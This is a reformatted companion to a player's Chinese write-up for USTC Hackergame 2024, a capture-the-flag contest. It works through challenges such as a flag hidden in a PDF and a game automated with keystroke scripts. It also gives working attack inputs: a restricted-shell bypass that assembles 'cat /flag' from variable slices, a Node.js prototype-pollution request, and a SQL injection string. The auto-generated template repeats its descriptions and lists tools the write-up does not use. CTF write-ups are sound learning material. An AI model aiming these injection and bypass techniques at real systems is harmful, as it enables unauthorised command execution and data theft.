# 莉特雅 literal writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F2DF1D06FE51B1F2`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/莉特雅literal/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/莉特雅literal/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

建议改为：《我们从未知道中国科学技术大学校内 CTF 战队有哪些》、《我们从未知道战队主页在哪》 找题找了十分钟，也不知道对不对，是不是 https://www.nebuu.la/ ?（哦抱歉，原来就在比赛主页下面啊，失敬失敬！） 找到一个： index-5c589ff418560b46.js 对应在网页里面敲 env 但是复制不出来的东西（大雾）。 啊这，还有一个就在下面。。。

## Concept

建议改为：《我们从未知道中国科学技术大学校内 CTF 战队有哪些》、《我们从未知道战队主页在哪》 找题找了十分钟，也不知道对不对，是不是 https://www.nebuu.la/ ?（哦抱歉，原来就在比赛主页下面啊，失敬失敬！） 找到一个： index-5c589ff418560b46.js 对应在网页里面敲 env 但是复制不出来的东西（大雾）。 啊这，还有一个就在下面。。。

## Objective

Reproduce the documented solution for 莉特雅 literal writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 签到题
- 喜欢做签到的 CTFer 你们好呀
- Q2: 众所周知，Hackergame 共约 25 道题目。近五年（不含今年）举办的 Hackergame 中，题目数量最接近这个数字的那一届比赛里有多少人注册参加？（30 分）
- 每日论文太多了！

## Tools

python, objdump, file, binwalk, hashcat, docker

## Phases

### analysis: 签到题

没什么好说的： 过！

Documented artifact:
${题目网站}/?pass=true

### analysis: 喜欢做签到的 CTFer 你们好呀

建议改为：《我们从未知道中国科学技术大学校内 CTF 战队有哪些》、《我们从未知道战队主页在哪》 找题找了十分钟，也不知道对不对，是不是 https://www.nebuu.la/ ?（哦抱歉，原来就在比赛主页下面啊，失敬失敬！） 找到一个： index-5c589ff418560b46.js 对应在网页里面敲 env 但是复制不出来的东西（大雾）。 啊这，还有一个就在下面。。。

**Expected:** atob(RkxBRz1mbGFne2FjdHVhbGx5X3RoZXJlc19hbm90aGVyX2ZsYWdfaGVyZV90cllfdG9fZjFuRF8xdF95MHVyc2VsZl9fX2pvaW5fdXNfdXN0Y19uZWJ1bGF9)

### analysis: Q2: 众所周知，Hackergame 共约 25 道题目。近五年（不含今年）举办的 Hackergame 中，题目数量最接近这个数字的那一届比赛里有多少人注册参加？（30 分）

比赛主页底下给的连接一个个打开，然后自己找往年题解数有多少道题： 得出 2019 年 28 题最接近，资料给出是明确的 2682 人。 参考资料： https://github.com/ustclug/hackergame2019-writeups https://lug.ustc.edu.cn/news/2019/12/hackergame-2019/ 答：2682

Documented artifact:
2023 29 题 超过 4100 人
2022 33 题 超过 4500 人
2021 31 题 4023 人注册
2020 31 题 3733 人注册
2019 28 题 2682 人注册 *

### analysis: 每日论文太多了！

好好好，你们已经优秀到在论文里藏 flag 是吧。 随便找个 pdf inspector（搜索：pdf inspector online）比如这里用了 pdfcrowd，然后导出里面的图像，最后一个黑底图片就是 flag。 右击，新标签页打开： 手敲出来 以前学 Media Stream Extension 的时候经常找和用 MP4 inspector，下意识就找 pdf inspector 了

Documented artifact:
<REDACTED_FLAG>

### analysis: 比大小王

state 状态外露，那么试试油猴脚本（已咕） + dispatchEvent 但是要么会做错，要么慢，那么这个题不能做，得绕掉。 上面那一串扔到 f12 控制台，记得开始答题后再运行，不然会时空穿越。

```js
var f = function(i){
  let [a, b] = state.values[i]
  val = a > b ? 'd' : 'a'
  document.dispatchEvent(new KeyboardEvent("keydown", { key: val}))
  document.dispatchEvent(new KeyboardEvent("keyup", { key: val}))
  setTimeout(f, 200, i+1)
}

setTimeout(f, 0, 0)
```

### analysis: 比大小王 (command 2)

state 状态外露，那么试试油猴脚本（已咕） + dispatchEvent 但是要么会做错，要么慢，那么这个题不能做，得绕掉。 上面那一串扔到 f12 控制台，记得开始答题后再运行，不然会时空穿越。

```js
submit(state.values.map((el)=>el[0]>el[1]?'>':'<'))
```

### analysis: 不宽的宽字符

试了两下 \0，要么我菜，要么不行。 我是 docker 受害者！一直收不到内容：我 patch 了题目代码，加上了 dump 相关变量和缓冲区的代码，然后看到输入一直是全零，心态爆炸💥，而且终端输入中文会乱码，直到 docker run --rm -i name < input （没有 -t）的时候发现能正常输入了。 思路是把两个 ascii 拼成一个 Unicode 字符，再 UTF-8 编码输进去就行了： 最后那个字符的作用是塞一个空字符，后面内容无所谓 我，还是懂一点 Unicode 的，什么码位，代理对，字形簇，甚至双向，emoji 序列（逃）

```python
>>> b'Z:\\theflag\x00\x10'.decode('utf16')
'㩚瑜敨汦条က'
```

### exploitation: PowerfulShell

下面是笔记 思路是活字印刷术，以 ~ 扩展为突破口，然后用 ${parameter:offset:length} 做活字印刷。 你把题目给的脚本改一下，然后用 hashcat 他们做的 maskprocessor 跑一下一下就能拿到可用字符集： 我构造的输入：

```bash
# bootstrap
__=~

# ls /player
${__:2:1}${__:7:1} ${__::1}

# ___=`ls /`
___=`${__:2:1}${__:7:1} ${__::1}`

# ____=`ls /bin`
____=`${__:2:1}${__:7:1} ${__::1}${___::3}`

${___:12} # -> etc

${___:15:1}${__:3:1}${___:14:1} # -> cat
```

### exploitation: PowerfulShell (command 2)

下面是笔记 思路是活字印刷术，以 ~ 扩展为突破口，然后用 ${parameter:offset:length} 做活字印刷。 你把题目给的脚本改一下，然后用 hashcat 他们做的 maskprocessor 跑一下一下就能拿到可用字符集： 我构造的输入：

```bash
mp ?a | bash patched.sh
```

### exploitation: PowerfulShell (command 3)

下面是笔记 思路是活字印刷术，以 ~ 扩展为突破口，然后用 ${parameter:offset:length} 做活字印刷。 你把题目给的脚本改一下，然后用 hashcat 他们做的 maskprocessor 跑一下一下就能拿到可用字符集： 我构造的输入：

```bash
# 活字印刷：启动！
__=~
# __='/player'

# ___=`ls /`
___=`${__:2:1}${__:7:1} ${__::1}`

# ____=`ls /bin` 用来拿 cat（懒得找 cat 的偏移了，于是活字印刷算了）
____=`${__:2:1}${__:7:1} ${__::1}${___::3}`

# cat /flag
${___:15:1}${__:3:1}${___:14:1} ${__::1}${___:17:4}
```

### analysis: Node.js is Web Scale

盲猜 prototype 但是实际上是 proto。 原型污染： 1. 设置 proto.nonexists 2. 执行 noexists 首先看了下 /flag 权限，再看了下自己，突然想到大家都能阅读的来着 (r--r--r--)，那就简单了： 利用原型机制：cmds 不存在的属性就会访问原型 proto；第一步利用 /set 接口污染之。 （当然搭建环境加调试代码试了下）

**Expected:** POST http://localhost:3000/set
Content-Type: application/json

{"key": "__proto__.exploit","value": "cat /flag"}

###

GET http://localhost:3000/execute?cmd=exploit

### analysis: 千里挑一

年轻人的第一次成功的白盒 SQL 注入 自己搭环境加调试试出来的（外加查 sql 注入教程（悲，还是太菜了））： F12 或者右键查看源代码，flag 在几万行下面。

Documented artifact:
?conversation_id=' or 1=1 and contents like '%flag%' --

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/莉特雅literal/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/莉特雅literal/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
